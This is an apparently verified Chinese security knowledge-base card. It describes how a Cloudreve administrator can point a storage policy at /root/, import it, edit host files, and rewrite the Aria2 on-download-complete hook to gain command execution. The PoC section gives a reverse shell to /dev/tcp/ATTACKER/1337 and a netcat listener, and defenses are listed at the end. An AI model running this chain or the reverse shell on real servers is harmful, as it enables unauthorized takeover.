---
id: web-golang-cloudreve-storage-policy-local-path-aria2-hook-rce
title: Cloudreve 存储策略指向本地目录：专家模式导入原始目录后用 Web 文件管理改写本机文件，篡改 Aria2 on-download-complete 钩子触发命令执行
type: scenario
domain: web
path: web/golang
technique: cloudreve-storage-policy-local-path-aria2-hook-rce
tags:
- cloudreve
- go
- storage-policy
- arbitrary-file-read
- arbitrary-file-write
- aria2
- rce
- post-exploitation
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1164
  verified_at: '2026-12-13T14:34:15+08:00'
  notes: 已对照原文及全部9张截图核对：专家模式存储路径/root/、存储文件名{originname}、关闭自动重命名、导入原始目录/root/至目的目录/、文件管理器可见credential.txt与backup.sh、docker exec确认编辑落到真实文件、新建离线下载任务后获得cloudreve用户shell均与截图一致；原文未展示/usr/aria2/aria2.conf对应策略细节，卡内已标medium并注明该未验证点；需要管理员权限属后渗透；原文未写受影响版本，未设versions
url: /docs/web/golang/web-golang-cloudreve-storage-policy-local-path-aria2-hook-rce/
draft: false
kb_aliases:
- Cloudreve 存储策略任意文件读写
- Cloudreve 导入原始目录
- Cloudreve 改 aria2.conf 钩子
- on-download-complete 反弹 shell
- Cloudreve 管理面板到 RCE
---

## 一句话结论

已取得 Cloudreve 管理员权限时，可新建“专家模式”存储策略把存储路径指向本地目录（如 `/root/`）、存储文件名设为 `{originname}` 并关闭自动重命名，再用仪表盘的“导入”把该原始目录导入管理员文件系统；此后通过 Web 文件管理器即可按 Cloudreve 进程权限读写该目录中的本机文件（原文实际改写了 `/usr/aria2/aria2.conf`），把 Aria2 的 `on-download-complete`/`on-bt-download-complete` 指向可写脚本，最后发起一次离线下载触发钩子，获得 Cloudreve 部署环境内的命令执行（原文 shell 用户为 `cloudreve`）。

## 原理

- **Cloudreve 的本地存储策略**：存储策略中“存储路径”决定文件在服务器上的物理存放目录，“存储文件名”模板（如 `{originname}`）决定物理文件名；专家模式下可关闭自动重命名并直接填写任意本地路径，保存后该策略即可用于存放/导入文件。
- **导入功能不复制文件，只登记路径**：仪表盘的“导入”按“原始目录路径”（原文 `/root/`）把已有文件导入指定用户的虚拟文件系统（目的目录 `/`），Cloudreve 只建立文件记录并指向原物理文件；因此之后在文件管理器里“在线编辑”改的就是原始目录中的真实文件。
- **路径不做沙箱限制**：原文在 `/root/` 策略下可读写该目录内容，并进一步改写了 `/usr/aria2/aria2.conf`（文章未展示指向 `/usr/aria2` 的策略配置细节，但说明同一思路可触达其他本地可写目录）。本质上这是管理员级“以 Cloudreve 进程权限读写本机文件”的能力。
- **Aria2 钩子项是天然的代码执行点**：Aria2 配置中的 `on-download-complete` 与 `on-bt-download-complete` 指定下载完成/种子下载完成后执行的命令或脚本路径。Cloudreve 集成 Aria2 提供离线下载，只要改掉配置文件并用 Cloudreve 发起一次离线下载（原文先“随便离线下载，重新加载 aria2.conf”使新配置生效），Aria2 就会以自身运行用户执行指定脚本。
- **为什么成立**：存储策略与导入本是迁移已有存储内容的管理功能，但“原始目录”由管理员任意填写且不与 Cloudreve 数据目录做白名单/沙箱校验；当 Cloudreve 与 Aria2 部署在同一环境（同容器/共享文件系统）且 Aria2 配置可被该路径触达时，文件读写就被转成了命令执行。

## 触发条件

- 已获得 Cloudreve 管理员权限（能新建/修改存储策略并执行导入任务）；这通常来自弱口令、配置泄露或其他漏洞的后渗透阶段。
- Cloudreve 部署环境中集成了 Aria2（离线下载功能可用），其配置文件（原文 `/usr/aria2/aria2.conf`）与一个可写的钩子脚本路径（原文 `/root/backup.sh`）能被上述文件读写能力触达。
- 存在可触发的离线下载入口（Cloudreve“离线下载”新建任务），且 Aria2 配置可被重新加载。
- 原文未展示 `/usr/aria2/aria2.conf` 对应的策略配置细节，复现时需先确认该路径对 Cloudreve 进程可读写。

## 利用步骤

1. 进入管理面板 → 存储策略，新建或编辑策略并进入专家模式：自动重命名选“否”，存储路径填 `/root/`，存储文件名填 `{originname}`，保存。
2. 仪表盘 → 导入：选择该存储策略，目标用户（如 admin），原始目录路径 `/root/`，目的目录路径 `/`，开启“递归导入子目录”，创建导入任务。
3. 在文件管理器中浏览导入结果（可见 `backup.sh`、`credential.txt` 等），在线编辑 `/root/backup.sh` 写入反弹 shell 脚本；原文用 `docker exec` 在容器内 `cat /root/backup.sh` 确认写入已落到真实文件。
4. 以同样方式改写 `/usr/aria2/aria2.conf`：保留或设置 `enable-rpc`、`rpc-listen-all` 等，并加入
   `on-bt-download-complete=/root/backup.sh`
   `on-download-complete=/root/backup.sh`
5. 让 Aria2 重新加载配置（原文：先随便发起一次离线下载，再重新加载 aria2.conf）。
6. 在 Cloudreve 中新建一个离线下载任务（任意 URL/磁力），下载完成后 Aria2 执行 `/root/backup.sh`，攻击端收到反弹 shell（原文 shell 用户为 cloudreve）。

## PoC

```bash
# /root/backup.sh（通过 Cloudreve 文件管理器在线编辑写入）
#!/bin/bash
bash -i >& /dev/tcp/ATTACKER/1337 0>&1

# 追加到 /usr/aria2/aria2.conf（同样通过文件管理器改写）
# on-bt-download-complete=/root/backup.sh
# on-download-complete=/root/backup.sh

# 攻击端监听
nc -lvnp 1337
# 然后在 Cloudreve「离线下载」新建任意任务触发，下载完成后执行钩子
```

## 变体与关联

- **同源文件写入的其他落点**：存储路径指向其他本地目录即可改写该目录下文件，例如其他服务的配置、启动脚本、Web 目录等；能否达成 RCE 取决于 Cloudreve 进程权限与目标文件的存在性/可写性。
- **Aria2 钩子 vs RPC 写入**：`[[web-generic-aria2-jsonrpc-adduri-dir-arbitrary-file-write-cron-rce]]` 是直接调用未授权 RPC 把文件写到任意路径（如 `/etc/cron.d`）；本卡是通过 Cloudreve 管理端文件读写改 Aria2 配置，再借其钩子执行，属于两条不同的 Aria2 利用面。
- **同类“管理端文件接口任意读写本机文件”**：1Panel 的 files/save 任意文件写入（`[[web-golang-1panel-files-save-arbitrary-file-write-authorized-keys]]`）与 files 下载任意读取（`[[web-golang-1panel-files-path-arbitrary-read-download]]`）思路相近，区别在入口与最终触发点。
- **后渗透定位**：Cloudreve 管理员权限通常来自其他入口（弱口令、泄露的密钥/配置、其他 Web 漏洞），本卡承接“已有管理员权限”之后的 RCE 链。

## 检测与防御

- 防御：严格限制 Cloudreve 存储策略的存储路径只能位于专用数据目录（可对本地存储做路径白名单/沙箱）；收紧管理员权限与后台访问控制，避免弱口令；Aria2 配置目录与钩子脚本目录不可被 Cloudreve 进程写入；Aria2 以最小权限用户运行，禁用不需要的 `on-*-complete` 钩子。
- 检测：审计存储策略中指向 `/root`、`/etc`、`/usr` 等系统路径的配置；监控“导入原始目录”为系统目录的导入任务；文件管理器中修改 Aria2 配置/脚本文件的行为；Aria2 下载完成后 spawn 出 shell 或异常外连；`aria2.conf` 变更与重新加载事件。
